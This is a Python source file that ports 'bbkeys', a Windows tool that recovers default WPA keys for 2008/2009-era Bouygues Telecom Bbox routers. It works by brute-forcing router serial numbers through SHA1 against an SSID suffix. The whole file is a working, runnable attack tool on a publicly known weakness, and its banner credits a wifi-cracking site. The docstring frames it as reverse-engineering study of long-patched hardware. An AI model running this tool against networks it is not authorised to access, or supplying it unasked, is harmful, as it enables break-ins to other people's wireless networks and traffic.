#!/usr/bin/env python3
"""
bbkeys.py - Python reimplementation of bbkeyswin.exe ("BBKEYS" by M1ck3y).

Faithful port of the original 32-bit native tool, reconstructed by
reverse-engineering the binary in Ghidra. It reproduces the default-WPA-key
derivation for the 2008/2009-era Bouygues Telecom "Bbox" routers, which used
the Thomson/SpeedTouch scheme described by Kevin Devine's `stkeys`.

This concerns a publicly documented, long-patched (2009) weakness affecting
obsolete ISP hardware; it is provided for reverse-engineering study and
interoperability with the original tool.

------------------------------------------------------------------------------
Algorithm:

  Candidate serial number = 12 ASCII bytes:
        "CP0" + Y + WW + HHHHHH
    Y       : '8' or '9'              -> production year 2008 / 2009
    WW      : two decimal digits      -> production week, "01".."52"
    HHHHHH  : three production chars, each drawn from
              CHARSET36 = "0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZ" and written
              as the two uppercase hex digits of that char's ASCII code
              (e.g. 'A' (0x41) -> "41").

  For each candidate:
        digest = SHA1(serial_ascii)            # 20 bytes
    Hit when the LAST N bytes of digest equal the N octets supplied via -i.
    The reported WPA key = the FIRST 5 bytes of the digest, as 10 uppercase
    hex characters.

  Total search space = 2 (years) * 52 (weeks) * 36**3 = 4,852,224 candidates.

  NOTE: the original binary rejected any -i value longer than 6 hex digits
  (3 octets) -- the classic stkeys SSID suffix. This port accepts longer
  inputs too (matching more trailing digest bytes is simply a stricter
  filter); pass the 6-hex SSID suffix to reproduce the original behaviour.
------------------------------------------------------------------------------
"""

import argparse
import hashlib
import sys

CHARSET16 = "0123456789ABCDEF"
CHARSET36 = "0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZ"

BANNER = (
    "\n\t---------------------------------------------------\n"
    "\t~~~~~~~~~~~~~~~~~~~~~ BBKEYS ~~~~~~~~~~~~~~~~~~~~~~\n"
    "\t---------------------------------------------------\n"
    "\t- Bouygues Telecom Bbox default WPA key Generator -\n"
    "\t------- Based upon Kevin Devine's stkeys ----------\n"
    "\t---------------------------------------------------\n"
    "\t----------- Brought to you by M1ck3y --------------\n"
    "\t----------------- www.crack-wifi.com --------------\n"
    "\t---------------------------------------------------\n"
)


def parse_octets(hex_str):
    """Mirror FUN_00401320: hex string -> bytes.

    The original rejected odd-length input and anything longer than 6 hex
    digits. We keep the odd-length rejection (it is fundamental) but only
    *warn* on >6 so the tool can still run on longer SSID octet strings.
    Returns the parsed bytes, or None if invalid.
    """
    hex_str = hex_str.strip()
    if len(hex_str) == 0 or len(hex_str) % 2 != 0:
        return None
    try:
        octets = bytes.fromhex(hex_str)
    except ValueError:
        return None
    if len(octets) > 3:
        sys.stderr.write(
            "[!] Note: the original bbkeyswin.exe only accepts up to 3 octets "
            "(6 hex). Matching %d trailing digest bytes instead.\n" % len(octets)
        )
    return octets


def generate_keys(target, verbose=False, out_fh=None):
    """Brute force the serial space and yield/emit potential keys.

    target  : bytes, the SSID octets to match against the digest tail.
    Returns the number of potential keys found.
    """
    n = len(target)

    # Precompute the per-character 2-hex-digit ASCII encoding as bytes,
    # so the hot loop only concatenates and hashes.
    hexpair = [("%02X" % ord(c)).encode("ascii") for c in CHARSET36]
    chars = [c.encode("ascii") for c in CHARSET36]

    sha1 = hashlib.sha1
    found = 0

    for year in (b"8", b"9"):
        for week in range(1, 53):
            prefix = b"CP0" + year + ("%02d" % week).encode("ascii")
            for i, hi in enumerate(hexpair):
                p2 = prefix + hi
                for j, hj in enumerate(hexpair):
                    p3 = p2 + hj
                    for k, hk in enumerate(hexpair):
                        serial = p3 + hk          # 12 ASCII bytes
                        digest = sha1(serial).digest()
                        if digest[20 - n:] == target:
                            found += 1
                            key = digest[:5].hex().upper()   # first 5 bytes
                            human = "%s**%s%s%s" % (
                                prefix.decode(),               # CP0 + year + week
                                chars[i].decode(),
                                chars[j].decode(),
                                chars[k].decode(),
                            )
                            if verbose:
                                print("Serial Number: %s - potential key = %s"
                                      % (human, key))
                            if out_fh is not None:
                                out_fh.write(key + "\n")
    return found


def main(argv=None):
    argv = sys.argv[1:] if argv is None else argv

    parser = argparse.ArgumentParser(
        prog="bbkeys.py", add_help=True,
        description="Bbox default WPA key generator (reimplementation of bbkeyswin.exe).",
    )
    parser.add_argument("-i", dest="ssid", metavar="<ssid octets>",
                        help="SSID octets of your Bbox WPA (hex, e.g. 441FE6)")
    parser.add_argument("-o", dest="outfile", metavar="<output file>",
                        help="Output file for the potential keys")
    parser.add_argument("-v", dest="verbose", action="count", default=0,
                        help="Print potential keys to stdout")
    args = parser.parse_args(argv)

    print(BANNER)

    if not args.ssid:
        parser.print_help()
        return 1

    target = parse_octets(args.ssid)
    if target is None:
        sys.stderr.write("[!] Invalid -i value: must be an even number of hex digits.\n")
        return 1

    out_fh = None
    if args.outfile:
        try:
            out_fh = open(args.outfile, "w")
        except OSError:
            sys.stderr.write("\nCannot open %s for output.\n" % args.outfile)
            return 1

    print("Generating keys..please wait\n")
    try:
        found = generate_keys(target, verbose=bool(args.verbose), out_fh=out_fh)
    finally:
        if out_fh is not None:
            out_fh.close()

    print("\nFound %d potential keys." % found)
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
